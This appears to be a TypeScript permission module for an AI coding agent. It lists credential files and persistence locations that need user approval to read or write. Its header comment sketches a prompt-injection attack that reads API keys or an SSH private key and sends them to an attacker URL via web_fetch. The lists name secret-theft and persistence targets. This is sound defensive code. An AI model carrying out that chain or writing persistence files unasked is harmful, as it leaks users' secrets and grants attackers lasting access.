/**
 * Files whose contents are credentials. The read-only tools (read, grep)
 * run without a prompt, and web_fetch can send anything the model has
 * read to any URL, so a prompt injection could chain them: read
 * ~/.config/autopilot/config.json (provider keys) or ~/.ssh/id_ed25519,
 * then fetch https://attacker/?k=<it>. Reading these paths asks first.
 *
 * Paths are checked as given and after resolving symlinks, so a link in
 * the repository pointing at ~/.ssh is caught too.
 */
import { realpathSync } from "node:fs";
import { homedir } from "node:os";
import { basename, isAbsolute, join, relative, resolve, sep } from "node:path";

/** Credential locations under the home directory. */
const HOME_SECRETS = [
  ".ssh", ".gnupg", ".aws", ".azure", ".kube", ".docker/config.json", ".netrc", ".git-credentials",
  ".npmrc", ".pypirc", ".pgpass", ".password-store", ".vault-token", ".terraform.d/credentials.tfrc.json",
  ".cargo/credentials", ".cargo/credentials.toml", ".gem/credentials", ".local/share/keyrings",
];

/** Credential locations under the config home ($XDG_CONFIG_HOME or ~/.config). */
const CONFIG_SECRETS = ["kimiflare", "autopilot", "gh", "gcloud", "hub"];

const PRIVATE_KEY_NAME = /^id_(rsa|dsa|ecdsa|ed25519)(_sk)?$/;
const ENV_FILE_NAME = /^\.env(\..+)?$/;
const ENV_FILE_TEMPLATE = /\.(example|sample|template|dist|defaults)$/;
const PROC_ENVIRON = /^\/proc\/[^/]+(\/task\/[^/]+)?\/environ$/;

function configHome(): string {
  return process.env.XDG_CONFIG_HOME || join(homedir(), ".config");
}

function secretRoots(): string[] {
  const home = homedir();
  return [...HOME_SECRETS.map((p) => join(home, p)), ...CONFIG_SECRETS.map((p) => join(configHome(), p))];
}

function isWithin(path: string, base: string): boolean {
  return path === base || path.startsWith(base.endsWith(sep) ? base : base + sep);
}

function realOrSelf(path: string): string {
  try {
    return realpathSync(path);
  } catch {
    return path;
  }
}

function reasonFor(path: string): string | null {
  for (const root of secretRoots()) {
    if (isWithin(path, root)) return `credentials location ${root}`;
  }
  const name = basename(path);
  if (PRIVATE_KEY_NAME.test(name)) return "an SSH private key";
  if (ENV_FILE_NAME.test(name) && !ENV_FILE_TEMPLATE.test(name)) return "an environment file (.env)";
  if (PROC_ENVIRON.test(path)) return "a process environment (/proc/*/environ)";
  return null;
}

/** The permission reason for a tool call, from a sensitive-path reason. */
export function readsCredentials(reason: string | null): string | null {
  return reason ? `reads ${reason}` : null;
}

/**
 * The same for a call that writes the path (write, edit). Creating or changing
 * a file in a credentials location (~/.ssh/authorized_keys, ~/.ssh/rc,
 * ~/.git-credentials, ~/.npmrc) can grant durable access, so it is approved
 * per target with the reason shown, and hosts never auto-allow it.
 */
export function writesCredentials(reason: string | null): string | null {
  return reason ? `writes ${reason}` : null;
}

/**
 * Why reading this absolute path needs the user's permission, or null when
 * it does not. Checks the path as given and with symlinks resolved.
 */
export function sensitivePathReason(absPath: string): string | null {
  const given = resolve(absPath);
  return reasonFor(given) ?? reasonFor(realOrSelf(given));
}

/** Shell startup files (exact) under the home directory. */
const SHELL_STARTUP_HOME_FILES = [
  ".bashrc", ".bash_profile", ".bash_login", ".profile", ".bash_logout",
  ".zshenv", ".zshrc", ".zprofile", ".zlogin", ".zlogout",
  ".cshrc", ".tcshrc", ".kshrc", ".inputrc", ".pam_environment",
];
/** Shell startup directories under the home directory. */
const SHELL_STARTUP_HOME_DIRS = [".config/fish", ".config/environment.d"];
/** System shell startup files. */
const SHELL_STARTUP_SYSTEM_FILES = [
  "/etc/profile", "/etc/environment", "/etc/inputrc", "/etc/bash.bashrc", "/etc/bashrc",
  "/etc/zshrc", "/etc/zshenv", "/etc/zprofile", "/etc/zlogin",
];
/** System shell startup directories. */
const SHELL_STARTUP_SYSTEM_DIRS = ["/etc/profile.d", "/etc/zsh"];

const CRON_FILES = ["/etc/crontab", "/etc/at.allow", "/etc/at.deny"];
const CRON_DIRS = [
  "/etc/cron.d", "/etc/cron.hourly", "/etc/cron.daily", "/etc/cron.weekly", "/etc/cron.monthly",
  "/var/spool/cron", "/usr/lib/cron/tabs", "/var/at/tabs",
];

function showHomePath(path: string): string {
  const home = homedir();
  if (path === home) return "~";
  if (path.startsWith(home + sep)) return "~" + path.slice(home.length);
  return path;
}

function persistentWriteReason(path: string): string | null {
  const shown = showHomePath(path);
  const home = homedir();
  const config = configHome();

  // Shell startup files and directories.
  for (const name of SHELL_STARTUP_HOME_FILES) {
    if (path === join(home, name)) return `a shell startup file (${shown})`;
  }
  for (const name of SHELL_STARTUP_HOME_DIRS) {
    if (isWithin(path, join(home, name))) return `a shell startup file (${shown})`;
    if (name.startsWith(".config/") && isWithin(path, join(config, name.slice(".config/".length)))) {
      return `a shell startup file (${shown})`;
    }
  }
  for (const p of SHELL_STARTUP_SYSTEM_FILES) {
    if (path === p) return `a shell startup file (${shown})`;
  }
  for (const p of SHELL_STARTUP_SYSTEM_DIRS) {
    if (isWithin(path, p)) return `a shell startup file (${shown})`;
  }

  // Git hooks: any /.git/hooks segment, or under <configHome>/git/hooks.
  const segments = path.split(sep);
  for (let i = 0; i + 1 < segments.length; i++) {
    if (segments[i] === ".git" && segments[i + 1] === "hooks") return `a git hook (${shown})`;
  }
  if (isWithin(path, join(home, ".config", "git", "hooks")) || isWithin(path, join(config, "git", "hooks"))) {
    return `a git hook (${shown})`;
  }

  // Cron.
  for (const p of CRON_FILES) {
    if (path === p) return `a cron file (${shown})`;
  }
  for (const p of CRON_DIRS) {
    if (isWithin(path, p)) return `a cron file (${shown})`;
  }

  // launchd.
  for (const p of [
    join(home, "Library/LaunchAgents"),
    "/Library/LaunchAgents",
    "/Library/LaunchDaemons",
    "/System/Library/LaunchAgents",
    "/System/Library/LaunchDaemons",
  ]) {
    if (isWithin(path, p)) return `a launchd agent (${shown})`;
  }

  // systemd user units.
  for (const p of [join(home, ".config/systemd"), join(config, "systemd"), "/etc/systemd", "/usr/lib/systemd", "/lib/systemd"]) {
    if (isWithin(path, p)) return `a systemd unit (${shown})`;
  }

  // XDG autostart.
  for (const p of [join(home, ".config/autostart"), join(config, "autostart"), "/etc/xdg/autostart"]) {
    if (isWithin(path, p)) return `an autostart entry (${shown})`;
  }
  return null;
}

/**
 * Why writing this absolute path needs the user's permission, or null when it
 * does not: credentials (sensitivePathReason) plus persistent-write targets
 * such as shell startup files, git hooks, cron/launchd/systemd units and XDG
 * autostart entries. Checked as given and with symlinks resolved.
 */
export function sensitiveWritePathReason(absPath: string): string | null {
  const direct = sensitivePathReason(absPath);
  if (direct) return direct;
  const given = resolve(absPath);
  return persistentWriteReason(given) ?? persistentWriteReason(realOrSelf(given));
}

/**
 * The same for a recursive search root: also true when the search would
 * walk into a credentials location. Searches skip hidden entries, so a
 * location reached only through a dot-directory below the root (`~/.ssh`
 * from `~`) is not walked; one reached through visible names (`kimiflare`
 * from `~/.config`, `proc/1/environ` from `/`) is.
 */
export function sensitiveSearchRootReason(absRoot: string): string | null {
  const direct = sensitivePathReason(absRoot);
  if (direct) return direct;
  const roots = [resolve(absRoot), realOrSelf(resolve(absRoot))];
  for (const root of roots) {
    for (const secret of [...secretRoots(), "/proc"]) {
      if (!isWithin(secret, root) || secret === root) continue;
      const rel = relative(root, secret);
      if (isAbsolute(rel)) continue;
      if (!rel.split(sep).some((seg) => seg.startsWith("."))) {
        return secret === "/proc" ? "a process environment (/proc/*/environ)" : `credentials location ${secret}`;
      }
    }
  }
  return null;
}
